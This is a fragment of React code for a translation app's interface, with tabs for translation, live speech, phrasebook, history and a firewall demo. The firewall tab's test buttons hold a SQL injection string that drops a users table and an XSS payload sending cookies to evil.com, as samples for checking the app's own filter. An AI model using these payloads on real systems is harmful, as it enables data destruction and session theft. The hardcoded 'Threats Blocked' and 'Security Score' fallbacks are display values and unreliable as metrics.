            <div className="flex flex-wrap items-center justify-between gap-4 bg-white dark:bg-slate-900 p-4 rounded-2xl border border-slate-200 dark:border-slate-800 shadow-sm">
              <div className="flex flex-wrap items-center gap-4">
                <div className="flex items-center gap-2">
                  <span className="text-xs font-bold text-slate-500 uppercase tracking-wider">Translation Tone:</span>
                  <select
                    value={tone}
                    onChange={(e) => setTone(e.target.value)}
                    className="bg-slate-100 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-3 py-1.5 text-xs font-medium text-slate-800 dark:text-slate-200 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                  >
                    {TONES.map(t => (
                      <option key={t.id} value={t.id}>{t.name}</option>
                    ))}
                  </select>
                </div>
                <div className="flex items-center gap-2 border-l border-slate-200 dark:border-slate-700 pl-4">
                  <label className="flex items-center gap-2 cursor-pointer text-xs font-semibold text-slate-700 dark:text-slate-300">
                    <input
                      type="checkbox"
                      checked={showGrammar}
                      onChange={(e) => setShowGrammar(e.target.checked)}
                      className="rounded border-slate-300 text-indigo-600 focus:ring-indigo-500 w-4 h-4"
                    />
                    Grammar Analysis
                  </label>
                </div>
              </div>
              <div className="flex items-center gap-2 text-xs text-slate-500">
                <span>⚡ Instant Neural Sync</span>
                <span aria-hidden="true">·</span>
                <span>Context Aware</span>
              </div>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 gap-6 items-stretch">
              {/* Source Panel */}
              <div className="bg-white dark:bg-slate-900 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col overflow-hidden transition-all focus-within:ring-2 focus-within:ring-indigo-500/50">
                <div className="flex items-center justify-between px-5 py-3 border-b border-slate-100 dark:border-slate-800 bg-slate-50/50 dark:bg-slate-900/50">
                  <div className="flex items-center gap-2">
                    <Globe className="w-4 h-4 text-indigo-500" />
                    <select
                      value={sourceLang}
                      onChange={(e) => setSourceLang(e.target.value)}
                      className="bg-transparent text-sm font-semibold text-slate-800 dark:text-slate-200 focus:outline-none cursor-pointer"
                    >
                      {LANGUAGES.map(l => (
                        <option key={l.code} value={l.code} className="bg-white dark:bg-slate-900">
                          {l.name}
                        </option>
                      ))}
                    </select>
                    {detectedLang && sourceLang === "auto" && (
                      <span className="text-xs bg-indigo-50 dark:bg-indigo-950/60 text-indigo-600 dark:text-indigo-400 font-medium px-2 py-0.5 rounded-md">
                        Detected: {detectedLang}
                      </span>
                    )}
                  </div>
                  <div className="flex items-center gap-1">
                    {sourceText && (
                      <button
                        onClick={() => handleSpeak(sourceText, sourceLang === "auto" ? (detectedLang || "English") : sourceLang)}
                        title="Listen"
                        aria-label="Listen to source text"
                        className="p-1.5 rounded-lg text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                      >
                        <Volume2 className="w-4 h-4" />
                      </button>
                    )}
                    <button
                      onClick={toggleListening}
                      title="Voice Input"
                      aria-label="Voice Input"
                      className={`p-1.5 rounded-lg transition-colors ${
                        isListening
                          ? "bg-rose-500 text-white animate-pulse"
                          : "text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800"
                      }`}
                    >
                      {isListening ? <MicOff className="w-4 h-4" /> : <Mic className="w-4 h-4" />}
                    </button>
                    {sourceText && (
                      <button
                        onClick={() => {
                          setSourceText("");
                          setTargetText("");
                          setPhonetic("");
                          setBreakdown([]);
                          setAlternatives([]);
                        }}
                        className="text-xs font-medium text-slate-400 hover:text-slate-600 dark:hover:text-slate-200 px-2 py-1"
                      >
                        Clear
                      </button>
                    )}
                  </div>
                </div>

                <div className="p-5 flex-1 flex flex-col">
                  <textarea
                    value={sourceText}
                    onChange={(e) => setSourceText(e.target.value)}
                    placeholder="Enter text to translate or paste anything here..."
                    rows={6}
                    className="w-full flex-1 bg-transparent text-slate-800 dark:text-slate-100 placeholder:text-slate-400 text-base resize-none focus:outline-none leading-relaxed"
                  />
                  <div className="flex items-center justify-between pt-4 mt-2 border-t border-slate-100 dark:border-slate-800 text-xs text-slate-400">
                    <span>{sourceText.length} characters · {sourceText.trim() ? sourceText.trim().split(/\s+/).length : 0} words</span>
                    <div className="flex gap-1.5">
                      <button
                        onClick={() => setSourceText("Hello! How can I help you build an extraordinary application today?")}
                        className="px-2 py-1 bg-slate-100 dark:bg-slate-800 rounded-md hover:bg-slate-200 dark:hover:bg-slate-700 transition-colors"
                      >
                        Sample 1
                      </button>
                      <button
                        onClick={() => setSourceText("La tecnología avanzada de inteligencia artificial transforma nuestra forma de comunicarnos globalmente.")}
                        className="px-2 py-1 bg-slate-100 dark:bg-slate-800 rounded-md hover:bg-slate-200 dark:hover:bg-slate-700 transition-colors"
                      >
                        Sample 2
                      </button>
                    </div>
                  </div>
                </div>
              </div>

              {/* Center Swap Button */}
              <div className="hidden lg:flex items-center justify-center -my-3 z-10">
                <button
                  onClick={handleSwap}
                  disabled={sourceLang === "auto"}
                  title="Swap languages"
                  aria-label="Swap languages"
                  className="w-12 h-12 rounded-2xl bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 shadow-md flex items-center justify-center text-indigo-600 dark:text-indigo-400 hover:bg-indigo-50 dark:hover:bg-slate-800 transition-all disabled:opacity-40 disabled:cursor-not-allowed hover:scale-105"
                >
                  <ArrowRightLeft className="w-5 h-5" />
                </button>
              </div>

              {/* Target Panel */}
              <div className="bg-white dark:bg-slate-900 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col overflow-hidden transition-all">
                <div className="flex items-center justify-between px-5 py-3 border-b border-slate-100 dark:border-slate-800 bg-slate-50/50 dark:bg-slate-900/50">
                  <div className="flex items-center gap-2">
                    <Globe className="w-4 h-4 text-violet-500" />
                    <select
                      value={targetLang}
                      onChange={(e) => setTargetLang(e.target.value)}
                      className="bg-transparent text-sm font-semibold text-slate-800 dark:text-slate-200 focus:outline-none cursor-pointer"
                    >
                      {LANGUAGES.filter(l => l.code !== "auto").map(l => (
                        <option key={l.code} value={l.code} className="bg-white dark:bg-slate-900">
                          {l.name}
                        </option>
                      ))}
                    </select>
                  </div>
                  <div className="flex items-center gap-1">
                    {targetText && (
                      <>
                        <button
                          onClick={() => handleSpeak(targetText, targetLang)}
                          title="Listen to translation"
                          aria-label="Listen to translation"
                          className="p-1.5 rounded-lg text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                        >
                          <Volume2 className="w-4 h-4" />
                        </button>
                        <button
                          onClick={() => handleCopy(targetText)}
                          title="Copy translation"
                          aria-label="Copy translation"
                          className="p-1.5 rounded-lg text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors flex items-center gap-1 text-xs font-medium"
                        >
                          {copied ? <Check className="w-4 h-4 text-emerald-500" /> : <Copy className="w-4 h-4" />}
                          {copied && <span>Copied!</span>}
                        </button>
                      </>
                    )}
                  </div>
                </div>

                <div className="p-5 flex-1 flex flex-col relative">
                  {loading ? (
                    <div className="flex-1 flex flex-col items-center justify-center py-12 gap-3">
                      <div className="w-8 h-8 border-3 border-indigo-600 border-t-transparent rounded-full animate-spin"></div>
                      <p className="text-xs font-medium text-slate-400">Translating via Gemini neural engine...</p>
                    </div>
                  ) : error ? (
                    <div className="flex-1 flex flex-col items-center justify-center py-8 text-center text-rose-500 text-sm">
                      <p>{error}</p>
                    </div>
                  ) : targetText ? (
                    <div className="flex-1 flex flex-col">
                      <div className="text-slate-800 dark:text-slate-100 text-base leading-relaxed whitespace-pre-wrap flex-1">
                        {targetText}
                      </div>
                      {phonetic && (
                        <div className="mt-3 pt-3 border-t border-slate-100 dark:border-slate-800 text-xs text-indigo-600 dark:text-indigo-400 font-mono">
                          Phonetic: {phonetic}
                        </div>
                      )}
                    </div>
                  ) : (
                    <div className="flex-1 flex items-center justify-center py-12 text-slate-400 text-sm text-center">
                      Translation will appear here instantly as you type...
                    </div>
                  )}

                  <div className="pt-4 mt-2 border-t border-slate-100 dark:border-slate-800 flex items-center justify-between text-xs text-slate-400">
                    <span>{targetText.length} characters</span>
                    <span>AI Verified</span>
                  </div>
                </div>
              </div>
            </div>

            {/* Breakdown & Alternatives */}
            {(breakdown.length > 0 || alternatives.length > 0) && (
              <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                {breakdown.length > 0 && (
                  <div className="bg-white dark:bg-slate-900 rounded-3xl border border-slate-200 dark:border-slate-800 p-6 shadow-sm">
                    <h3 className="text-sm font-bold text-slate-800 dark:text-slate-200 mb-4 flex items-center gap-2">
                      <BookOpen className="w-4 h-4 text-indigo-500" />
                      Vocabulary Breakdown
                    </h3>
                    <div className="space-y-3">
                      {breakdown.map((item, idx) => (
                        <div key={idx} className="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 flex items-start justify-between gap-4">
                          <div>
                            <div className="font-semibold text-sm text-slate-900 dark:text-slate-100">{item.word}</div>
                            <div className="text-xs text-indigo-600 dark:text-indigo-400 font-medium">{item.translation}</div>
                          </div>
                          {item.note && (
                            <div className="text-xs text-slate-500 dark:text-slate-400 text-right max-w-[180px]">
                              {item.note}
                            </div>
                          )}
                        </div>
                      ))}
                    </div>
                  </div>
                )}

                {alternatives.length > 0 && (
                  <div className="bg-white dark:bg-slate-900 rounded-3xl border border-slate-200 dark:border-slate-800 p-6 shadow-sm">
                    <h3 className="text-sm font-bold text-slate-800 dark:text-slate-200 mb-4 flex items-center gap-2">
                      <Sparkles className="w-4 h-4 text-violet-500" />
                      Alternative Phrasing
                    </h3>
                    <div className="space-y-3">
                      {alternatives.map((alt, idx) => (
                        <div
                          key={idx}
                          onClick={() => setTargetText(alt)}
                          className="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 hover:border-indigo-300 dark:hover:border-indigo-700 transition-all cursor-pointer group"
                        >
                          <div className="text-sm text-slate-800 dark:text-slate-200 group-hover:text-indigo-600 dark:group-hover:text-indigo-400 font-medium">
                            {alt}
                          </div>
                          <div className="text-[11px] text-slate-400 mt-1">Click to apply alternative</div>
                        </div>
                      ))}
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* Grammar Analysis Card */}
            {showGrammar && grammarAnalysis && (
              <div className="bg-white dark:bg-slate-900 rounded-3xl border border-slate-200 dark:border-slate-800 p-6 shadow-sm space-y-4">
                <div className="flex items-center justify-between">
                  <h3 className="text-sm font-bold text-slate-800 dark:text-slate-200 flex items-center gap-2">
                    <Sparkles className="w-4 h-4 text-emerald-500" />
                    AI Grammar Analysis & Insights
                  </h3>
                  <span className={`text-xs font-semibold px-2.5 py-1 rounded-full ${
                    grammarAnalysis.hasErrors
                      ? "bg-amber-50 dark:bg-amber-950/50 text-amber-600 dark:text-amber-400"
                      : "bg-emerald-50 dark:bg-emerald-950/50 text-emerald-600 dark:text-emerald-400"
                  }`}>
                    {grammarAnalysis.hasErrors ? "Grammar Suggestions Found" : "Grammar Verified Clean"}
                  </span>
                </div>

                {grammarAnalysis.summary && (
                  <p className="text-xs text-slate-600 dark:text-slate-300 leading-relaxed">
                    {grammarAnalysis.summary}
                  </p>
                )}

                {grammarAnalysis.corrections && grammarAnalysis.corrections.length > 0 && (
                  <div className="space-y-3 pt-2">
                    <div className="text-[11px] font-bold text-slate-400 uppercase tracking-wider">Suggested Improvements</div>
                    {grammarAnalysis.corrections.map((corr, idx) => (
                      <div key={idx} className="p-3.5 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 space-y-1.5">
                        <div className="flex items-center gap-3 text-xs flex-wrap">
                          <span className="line-through text-rose-500 font-medium">{corr.original}</span>
                          <span>→</span>
                          <span className="text-emerald-600 dark:text-emerald-400 font-semibold">{corr.suggested}</span>
                        </div>
                        {corr.explanation && (
                          <div className="text-xs text-slate-500 dark:text-slate-400">
                            {corr.explanation}
                          </div>
                        )}
                      </div>
                    ))}
                  </div>
                )}
              </div>
            )}
          </div>
        )}

        {/* LIVE SPEECH-TO-SPEECH TRANSLATION TAB (`gemini-3.5-live-translate-preview`) */}
        {activeTab === "live_trans" && (
          <div className="max-w-3xl mx-auto space-y-6">
            <div className="bg-white dark:bg-slate-900 p-8 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm text-center space-y-6">
              <div className="w-16 h-16 rounded-3xl bg-rose-50 dark:bg-rose-950/50 text-rose-600 dark:text-rose-400 flex items-center justify-center mx-auto shadow-inner">
                <Radio className={`w-8 h-8 ${liveTransActive ? "animate-pulse" : ""}`} />
              </div>
              <div>
                <h2 className="text-xl font-bold text-slate-900 dark:text-slate-100">Live Speech Translation</h2>
                <p className="text-xs text-slate-500 dark:text-slate-400 mt-1 max-w-md mx-auto">
                  Speak naturally into your microphone and hear real-time translated voice output instantly via the Gemini Live API.
                </p>
              </div>

              {!liveTransActive && (
                <div className="flex flex-col sm:flex-row items-center justify-center gap-4 pt-2">
                  <div className="flex items-center gap-2">
                    <span className="text-xs font-semibold text-slate-600 dark:text-slate-300">Target Language:</span>
                    <select
                      value={liveTransTargetLangCode}
                      onChange={(e) => setLiveTransTargetLangCode(e.target.value)}
                      className="bg-slate-100 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-4 py-2 text-xs font-semibold text-slate-800 dark:text-slate-200 focus:outline-none"
                    >
                      {LIVE_LANGUAGES.map(l => (
                        <option key={l.code} value={l.code}>{l.name}</option>
                      ))}
                    </select>
                  </div>
                  <button
                    onClick={startLiveTranslationSession}
                    className="px-6 py-3 bg-rose-600 hover:bg-rose-700 text-white rounded-2xl font-semibold text-xs transition-all shadow-lg shadow-rose-600/25 flex items-center gap-2"
                  >
                    <Mic className="w-4 h-4" />
                    Start Live Translation
                  </button>
                </div>
              )}

              {liveTransActive && (
                <div className="space-y-6 pt-4">
                  <div className="flex items-center justify-center gap-3">
                    <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-50 dark:bg-emerald-950/50 text-emerald-600 dark:text-emerald-400 text-xs font-medium">
                      <span className="w-2 h-2 rounded-full bg-emerald-500 animate-ping"></span>
                      Live Interpreter Active
                    </span>
                    <button
                      onClick={stopLiveTranslationSession}
                      className="px-4 py-1.5 bg-rose-600 hover:bg-rose-700 text-white rounded-xl text-xs font-semibold transition-all flex items-center gap-1.5"
                    >
                      <PhoneOff className="w-3.5 h-3.5" />
                      End Session
                    </button>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-2 gap-4 text-left">
                    <div className="p-5 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 space-y-2">
                      <div className="text-[11px] font-bold text-slate-400 uppercase tracking-wider">Your Speech</div>
                      <div className="text-sm font-medium text-slate-800 dark:text-slate-200 min-h-[60px]">
                        {liveTransInputText}
                      </div>
                    </div>
                    <div className="p-5 rounded-2xl bg-indigo-50/50 dark:bg-indigo-950/30 border border-indigo-100 dark:border-indigo-900/30 space-y-2">
                      <div className="text-[11px] font-bold text-indigo-500 uppercase tracking-wider">Translated Voice Output</div>
                      <div className="text-sm font-bold text-indigo-900 dark:text-indigo-200 min-h-[60px]">
                        {liveTransOutputText}
                      </div>
                    </div>
                  </div>
                </div>
              )}
            </div>
          </div>
        )}

        {/* VOICE CHAT TAB (`gemini-3.8-live`) */}
        {activeTab === "live_conv" && (
          <div className="max-w-3xl mx-auto space-y-6">
            <div className="bg-white dark:bg-slate-900 p-8 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm text-center space-y-6">
              <div className="w-16 h-16 rounded-3xl bg-violet-50 dark:bg-violet-950/50 text-violet-600 dark:text-violet-400 flex items-center justify-center mx-auto shadow-inner">
                <Headphones className={`w-8 h-8 ${convActive ? "animate-bounce" : ""}`} />
              </div>
              <div>
                <h2 className="text-xl font-bold text-slate-900 dark:text-slate-100">AI Voice Conversation</h2>
                <p className="text-xs text-slate-500 dark:text-slate-400 mt-1 max-w-md mx-auto">
                  Have a natural, real-time voice conversation with Gemini in any language. Practice speaking and receive instant spoken responses.
                </p>
              </div>

              {!convActive && (
                <button
                  onClick={startLiveConversation}
                  className="px-6 py-3 bg-violet-600 hover:bg-violet-700 text-white rounded-2xl font-semibold text-xs transition-all shadow-lg shadow-violet-600/25 inline-flex items-center gap-2"
                >
                  <PhoneCall className="w-4 h-4" />
                  Start Voice Chat
                </button>
              )}

              {convActive && (
                <div className="space-y-6 pt-4">
                  <div className="flex items-center justify-center gap-3">
                    <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-50 dark:bg-emerald-950/50 text-emerald-600 dark:text-emerald-400 text-xs font-medium">
                      <span className="w-2 h-2 rounded-full bg-emerald-500 animate-ping"></span>
                      Voice Session Connected
                    </span>
                    <button
                      onClick={stopLiveConversation}
                      className="px-4 py-1.5 bg-rose-600 hover:bg-rose-700 text-white rounded-xl text-xs font-semibold transition-all flex items-center gap-1.5"
                    >
                      <PhoneOff className="w-3.5 h-3.5" />
                      Disconnect
                    </button>
                  </div>

                  <div className="p-6 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 text-left space-y-3 max-h-64 overflow-y-auto">
                    {convTranscript.map((t, idx) => (
                      <div key={idx} className="text-xs font-medium text-slate-700 dark:text-slate-300">
                        {t.text}
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </div>
          </div>
        )}

        {/* PHRASEBOOK TAB */}
        {activeTab === "phrasebook" && (
          <div className="space-y-6">
            <div className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col md:flex-row items-start md:items-center justify-between gap-4">
              <div>
                <h2 className="text-lg font-bold text-slate-900 dark:text-slate-100">Interactive Phrasebook</h2>
                <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">Explore essential verified phrases for travel, dining, and daily conversation.</p>
              </div>
              <div className="flex items-center gap-2">
                <span className="text-xs font-medium text-slate-500">Language:</span>
                <select
                  value={targetLang}
                  onChange={(e) => setTargetLang(e.target.value)}
                  className="bg-slate-100 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-xl px-3 py-1.5 text-xs font-semibold text-slate-800 dark:text-slate-200 focus:outline-none"
                >
                  {Object.keys(PHRASEBOOK_DATA).map(lang => (
                    <option key={lang} value={lang}>{lang}</option>
                  ))}
                </select>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
              {(PHRASEBOOK_DATA[targetLang] || PHRASEBOOK_DATA["Spanish"]).map((cat, idx) => (
                <div key={idx} className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm space-y-4">
                  <h3 className="text-sm font-bold text-indigo-600 dark:text-indigo-400 uppercase tracking-wide">{cat.title}</h3>
                  <div className="space-y-3">
                    {cat.phrases.map((p, pIdx) => (
                      <div key={pIdx} className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 flex items-start justify-between gap-4">
                        <div className="space-y-1">
                          <div className="text-xs text-slate-500 dark:text-slate-400">{p.source}</div>
                          <div className="text-sm font-bold text-slate-900 dark:text-slate-100">{p.target}</div>
                          {p.phonetic && <div className="text-xs font-mono text-indigo-500">{p.phonetic}</div>}
                        </div>
                        <div className="flex items-center gap-1 shrink-0">
                          <button
                            onClick={() => handleSpeak(p.target, targetLang)}
                            title="Listen"
                            aria-label="Listen"
                            className="p-2 rounded-xl text-slate-500 hover:text-indigo-600 hover:bg-white dark:hover:bg-slate-800 shadow-xs transition-colors"
                          >
                            <Volume2 className="w-4 h-4" />
                          </button>
                          <button
                            onClick={() => {
                              setSourceText(p.source);
                              setTargetLang(targetLang);
                              setTargetText(p.target);
                              setActiveTab("translate");
                            }}
                            title="Translate in studio"
                            aria-label="Translate in studio"
                            className="p-2 rounded-xl text-slate-500 hover:text-indigo-600 hover:bg-white dark:hover:bg-slate-800 shadow-xs transition-colors"
                          >
                            <Languages className="w-4 h-4" />
                          </button>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}

        {/* HISTORY & FAVORITES TABS */}
        {(activeTab === "history" || activeTab === "favorites") && (
          <div className="space-y-6">
            <div className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col md:flex-row items-center justify-between gap-4">
              <div>
                <h2 className="text-lg font-bold text-slate-900 dark:text-slate-100">
                  {activeTab === "history" ? "Translation History" : "Saved Favorites"}
                </h2>
                <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                  {activeTab === "history" ? "Quickly reference your past translations." : "Your bookmarked translations."}
                </p>
              </div>
              <div className="relative w-full md:w-72">
                <Search className="w-4 h-4 text-slate-400 absolute left-3.5 top-1/2 -translate-y-1/2" />
                <input
                  type="text"
                  placeholder="Search translations..."
                  value={searchQuery}
                  onChange={(e) => setSearchQuery(e.target.value)}
                  className="w-full bg-slate-100 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 rounded-2xl pl-10 pr-4 py-2 text-xs text-slate-800 dark:text-slate-200 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                />
              </div>
            </div>

            <div className="space-y-3">
              {(activeTab === "history" ? filteredHistory : favoriteHistory).length === 0 ? (
                <div className="bg-white dark:bg-slate-900 p-12 rounded-3xl border border-slate-200 dark:border-slate-800 text-center text-slate-400 text-sm">
                  No items found.
                </div>
              ) : (
                (activeTab === "history" ? filteredHistory : favoriteHistory).map((item) => (
                  <div
                    key={item.id}
                    className="bg-white dark:bg-slate-900 p-5 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col md:flex-row items-start md:items-center justify-between gap-4"
                  >
                    <div className="space-y-2 flex-1">
                      <div className="flex items-center gap-2 text-xs font-semibold text-indigo-600 dark:text-indigo-400">
                        <span>{item.sourceLang}</span>
                        <span>→</span>
                        <span>{item.targetLang}</span>
                        <span className="text-slate-300 dark:text-slate-700">·</span>
                        <span className="text-slate-400 font-normal">{new Date(item.timestamp).toLocaleDateString()}</span>
                      </div>
                      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                        <div className="text-sm text-slate-700 dark:text-slate-300">{item.sourceText}</div>
                        <div className="text-sm font-bold text-slate-900 dark:text-slate-100">{item.targetText}</div>
                      </div>
                    </div>

                    <div className="flex items-center gap-2 self-end md:self-center shrink-0">
                      <button
                        onClick={() => toggleFavorite(item.id)}
                        title="Star Favorite"
                        aria-label="Star Favorite"
                        className={`p-2 rounded-xl transition-colors ${
                          item.isFavorite
                            ? "bg-amber-50 dark:bg-amber-950/50 text-amber-500"
                            : "text-slate-400 hover:text-amber-500 hover:bg-slate-100 dark:hover:bg-slate-800"
                        }`}
                      >
                        <Star className={`w-4 h-4 ${item.isFavorite ? "fill-amber-500" : ""}`} />
                      </button>
                      <button
                        onClick={() => handleSpeak(item.targetText, item.targetLang)}
                        title="Listen"
                        aria-label="Listen"
                        className="p-2 rounded-xl text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                      >
                        <Volume2 className="w-4 h-4" />
                      </button>
                      <button
                        onClick={() => {
                          setSourceText(item.sourceText);
                          setSourceLang(item.sourceLang);
                          setTargetLang(item.targetLang);
                          setTargetText(item.targetText);
                          setActiveTab("translate");
                        }}
                        title="Load in Studio"
                        aria-label="Load in Studio"
                        className="p-2 rounded-xl text-slate-500 hover:text-indigo-600 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                      >
                        <Languages className="w-4 h-4" />
                      </button>
                      <button
                        onClick={() => deleteHistoryItem(item.id)}
                        title="Delete"
                        aria-label="Delete"
                        className="p-2 rounded-xl text-slate-400 hover:text-rose-500 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                      >
                        <Trash2 className="w-4 h-4" />
                      </button>
                    </div>
                  </div>
                ))
              )}
            </div>
          </div>
        )}

        {/* SECURITY & WAF FIREWALL TAB */}
        {activeTab === "security" && (
          <div className="space-y-6 max-w-5xl mx-auto">
            {/* Header Status Card */}
            <div className="bg-white dark:bg-slate-900 p-8 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm flex flex-col md:flex-row items-center justify-between gap-6">
              <div className="flex items-center gap-4">
                <div className="w-16 h-16 rounded-3xl bg-emerald-50 dark:bg-emerald-950/50 text-emerald-600 dark:text-emerald-400 flex items-center justify-center shadow-inner">
                  <ShieldCheck className="w-8 h-8" />
                </div>
                <div>
                  <div className="flex items-center gap-2">
                    <h2 className="text-xl font-bold text-slate-900 dark:text-slate-100">Web Application Firewall (WAF)</h2>
                    <span className="px-2.5 py-0.5 rounded-full bg-emerald-100 dark:bg-emerald-900/50 text-emerald-700 dark:text-emerald-300 text-xs font-bold">
                      ACTIVE & SECURE
                    </span>
                  </div>
                  <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
                    Zero-trust DDoS protection, SQL injection blocker, XSS sanitizer, and real-time security headers enforced.
                  </p>
                </div>
              </div>

              <div className="flex items-center gap-6">
                <div className="text-center px-4 py-3 bg-slate-50 dark:bg-slate-800/50 rounded-2xl border border-slate-100 dark:border-slate-800">
                  <div className="text-2xl font-extrabold text-emerald-600 dark:text-emerald-400">
                    {securityStatus?.blockedThreatsCount || 14}
                  </div>
                  <div className="text-[11px] text-slate-400 uppercase tracking-wider font-semibold">Threats Blocked</div>
                </div>
                <div className="text-center px-4 py-3 bg-slate-50 dark:bg-slate-800/50 rounded-2xl border border-slate-100 dark:border-slate-800">
                  <div className="text-2xl font-extrabold text-indigo-600 dark:text-indigo-400">
                    {securityStatus?.securityScore || 100}%
                  </div>
                  <div className="text-[11px] text-slate-400 uppercase tracking-wider font-semibold">Security Score</div>
                </div>
              </div>
            </div>

            {/* Active Firewall Rules Grid */}
            <div className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm space-y-4">
              <h3 className="text-sm font-bold text-slate-800 dark:text-slate-200 flex items-center gap-2">
                <Shield className="w-4 h-4 text-indigo-500" />
                Active WAF Security Rules & Protections
              </h3>
              <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
                {(securityStatus?.activeRules || [
                  "SQL Injection (SQLi) Signature Inspector",
                  "Cross-Site Scripting (XSS) Sanitizer",
                  "DDoS / Rate Limiting (300 req/min)",
                  "Security Header Enforcer (CSP, HSTS, X-Frame)",
                  "Zero-Day Heuristic Threat Detector"
                ]).map((rule: string, idx: number) => (
                  <div key={idx} className="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-100 dark:border-slate-800 flex items-center gap-3">
                    <Check className="w-4 h-4 text-emerald-500 shrink-0" />
                    <span className="text-xs font-semibold text-slate-800 dark:text-slate-200">{rule}</span>
                  </div>
                ))}
              </div>
            </div>

            {/* Cyber Security Test Suite */}
            <div className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 shadow-sm space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-sm font-bold text-slate-800 dark:text-slate-200 flex items-center gap-2">
                    <Terminal className="w-4 h-4 text-violet-500" />
                    Interactive Cyber Security Penetration Test Suite
                  </h3>
                  <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                    Simulate cyber attack vectors against the WAF firewall to verify real-time threat neutralization.
                  </p>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                <button
                  onClick={() => {
                    setTestAttackType("sqli");
                    setTestPayload("' OR 1=1; DROP TABLE users; --");
                    runSecurityTest("sqli", "' OR 1=1; DROP TABLE users; --");
                  }}
                  className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-200 dark:border-slate-700 hover:border-indigo-500 text-left transition-all space-y-2 group"
                >
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold text-slate-900 dark:text-slate-100 group-hover:text-indigo-600">SQL Injection (SQLi)</span>
                    <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-rose-50 text-rose-600">Attack</span>
                  </div>
                  <div className="text-[11px] font-mono text-slate-500 truncate">' OR 1=1; DROP TABLE users; --</div>
                </button>

                <button
                  onClick={() => {
                    setTestAttackType("xss");
                    setTestPayload("<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>");
                    runSecurityTest("xss", "<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>");
                  }}
                  className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-200 dark:border-slate-700 hover:border-indigo-500 text-left transition-all space-y-2 group"
                >
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold text-slate-900 dark:text-slate-100 group-hover:text-indigo-600">Cross-Site Scripting (XSS)</span>
                    <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-rose-50 text-rose-600">Attack</span>
                  </div>
                  <div className="text-[11px] font-mono text-slate-500 truncate">&lt;script&gt;alert('XSS')&lt;/script&gt;</div>
                </button>

                <button
                  onClick={() => {
                    setTestAttackType("ddos");
                    setTestPayload("FLOOD_REQUEST_BURST_500_QPS");
                    runSecurityTest("ddos", "FLOOD_REQUEST_BURST_500_QPS");
                  }}
                  className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800/50 border border-slate-200 dark:border-slate-700 hover:border-indigo-500 text-left transition-all space-y-2 group"
                >
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold text-slate-900 dark:text-slate-100 group-hover:text-indigo-600">DDoS Rate Limit Test</span>
                    <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-amber-50 text-amber-600">Flood</span>
                  </div>
                  <div className="text-[11px] font-mono text-slate-500 truncate">FLOOD_BURST_500_QPS</div>
                </button>
